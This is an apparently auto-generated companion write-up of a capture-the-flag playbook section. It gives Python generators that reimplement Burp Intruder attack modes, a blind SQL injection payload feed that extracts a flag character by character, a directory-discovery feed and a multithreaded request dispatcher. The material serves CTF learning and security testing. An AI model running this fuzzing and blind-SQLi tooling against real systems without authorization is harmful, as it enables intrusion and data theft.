# Python Requests Toolkit — Burp Intruder in Python - 7. Generator/Yield Feeds — wordlist stream, pat stream, blind sqli, discovery, Dispatchers

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4D7EA6E436986CD4`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/python-requests.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/python-requests.md#2-setup-session-scaffold-proxy-verify
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Streaming via yield + rglob avoids OOM on raft-large. zip for pitchfork, product for cluster. Includes cluster_product and sniper/pitchfork dispatchers. The processing chain consumes feed output.

## Concept

Streaming via yield + rglob avoids OOM on raft-large. zip for pitchfork, product for cluster. Includes cluster_product and sniper/pitchfork dispatchers. The processing chain consumes feed output.

## Objective

Apply the documented 7. Generator/Yield Feeds — wordlist stream, pat stream, blind sqli, discovery, Dispatchers technique when a challenge shows the same pattern.

## Prerequisites

- One Session per thread. Centralize UA, proxy, verify, timeout. The processing chain runs before sess.get.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- One Session per thread. Centralize UA, proxy, verify, timeout. The processing chain runs before sess.get.
- 2. Setup — Session Scaffold, Proxy, Verify
- Validates logic, grep, and hit detection before scaling. Processing chain wraps payloads before quote.
- 3. Intruder — Sync Baseline (Correct Before Fast)
- Session is not thread-safe — create one per worker. Use as_completed + <REDACTED_FLAG>
- 4. Intruder — ThreadPoolExecutor (30 Workers, Per-Thread Session)
- Search ctf-web/payloads/PayloadsAllTheThings → ~/.ctf-tools fallback. Capped 200 for demo. Processing chain wraps PAT output before quote.
- 6. Payload Deploy — PAT Loader (load pat, Cap 200)
- Streaming via yield + rglob avoids OOM on raft-large. zip for pitchfork, product for cluster. Includes cluster_product and sniper/pitchfork dispatchers. The processing chain consum
- 7. Generator/Yield Feeds — wordlist stream, pat stream, blind sqli, discovery, Dispatchers

## Tools

burpsuite, python

## Phases

### analysis: Recognize 7. Generator/Yield Feeds — wordlist stream, pat stream, blind sqli, discovery, Dispatchers

Streaming via yield + rglob avoids OOM on raft-large. zip for pitchfork, product for cluster. Includes cluster_product and sniper/pitchfork dispatchers. The processing chain consumes feed output.

### exploitation: 7. Generator/Yield Feeds — wordlist stream, pat stream, blind sqli, discovery, Dispatchers

Apply the documented 7. generator/yield feeds — wordlist stream, pat stream, blind sqli, discovery, dispatchers technique with challenge-specific parameters and inspect the result.

```python
from pathlib import Path
import itertools
import string
import urllib.parse
def wordlist_stream(path):
    with open(path, encoding="utf-8", errors="ignore") as f:
        for line in f:
            s = line.strip()
            if s and not s.startswith("#"):
                yield s
def pat_stream(category="SQL Injection", cap=200):
    primary = Path("ctf-web/payloads/PayloadsAllTheThings") / category
    fallback = Path.home() / ".ctf-tools" / "PayloadsAllTheThings" / category
    pat = primary if primary.exists() else fallback
    if not pat.exists():
        return
        yield
    for f in pat.rglob("*.txt"):
        for line in f.read_text(errors="ignore").splitlines()[:cap]:
            s = line.strip()
            if s:
                yield s
        break
def blind_sqli_char_feed(url_template, charset=None, prefix_tmpl="' OR ASCII(SUBSTR((SELECT flag FROM flag),{i},1))={c}-- -"):
    if charset is None:
        charset = string.ascii_letters + string.digits + "{}_"
    i = 1
    while True:
        for ch in charset:
            payload = prefix_tmpl.format(i=i, c=ord(ch))
            yield url_template.replace("FUZZ", urllib.parse.quote(payload, safe=""))
        i += 1
def discovery_feed(base_with_FUZZ, words_path, exts=("", ".php", ".bak", ".txt")):
    for w in wordlist_stream(words_path):
        for e in exts:
            yield base_with_FUZZ.replace("FUZZ", f"{w}{e}")
def cluster_product(*sets, cap=50000):
    yield from itertools.islice(itertools.product(*sets), cap)
```

### analysis: 7. Generator/Yield Feeds — wordlist stream, pat stream, blind sqli, discovery, Dispatchers (implementation 2)

Apply the documented 7. generator/yield feeds — wordlist stream, pat stream, blind sqli, discovery, dispatchers technique with challenge-specific parameters and inspect the result.

```python
import itertools
import urllib.parse
def render(template, positions, values):
    out = template
    for pos, val in zip(positions, values):
        out = out.replace(pos, urllib.parse.quote(str(val), safe=""))
    return out
def sniper(template, positions, payloads):
    for pos in positions:
        for p in payloads:
            vals = [p if positions[i] == pos else "base" for i in range(len(positions))]
            yield render(template, positions, vals)
def battering_ram(template, positions, payloads):
    for p in payloads:
        yield render(template, positions, [p] * len(positions))
def pitchfork(template, positions, *sets):
    for combo in zip(*sets):
        yield render(template, positions, combo)
def cluster_bomb(template, positions, *sets, cap=50000):
    for combo in itertools.islice(itertools.product(*sets), cap):
        yield render(template, positions, combo)
def sniper_dispatcher(t,p,pl):
    yield from sniper(t,p,pl)
def pitchfork_dispatcher(t,p,*s):
    yield from pitchfork(t,p,*s)
def intruder_from_feed(url_template, feed_gen, threads=30):
    from concurrent.futures import ThreadPoolExecutor, as_completed
    import requests
    BATCH=threads*2; it=iter(feed_gen)
    def worker(u):
        import requests
        s=requests.Session()
        try:
            r=s.get(u,timeout=10); return u,("<REDACTED_FLAG>" in r.text.lower() or r.status_code not in (200,404))
        except requests.RequestException: return u,False
    while True:
        batch=list(itertools.islice(it,BATCH))
        if not batch: break
        with ThreadPoolExecutor(max_workers=threads) as ex:
            for f in as_completed({ex.submit(worker,u):u for u in batch}):
                u,hit=f.result()
                if hit: return u
    return None
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/python-requests.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/python-requests.md#2-setup-session-scaffold-proxy-verify
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/python-requests.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/python-requests.md#3-intruder-sync-baseline-correct-before-fast
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/python-requests.md#4-intruder-threadpoolexecutor-30-workers-per-thread-session
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/python-requests.md#6-payload-deploy-pat-loader-load-pat-cap-200
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/python-requests.md#7-generatoryield-feeds-wordlist-stream-pat-stream-blind-sqli-discovery-dispatchers

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
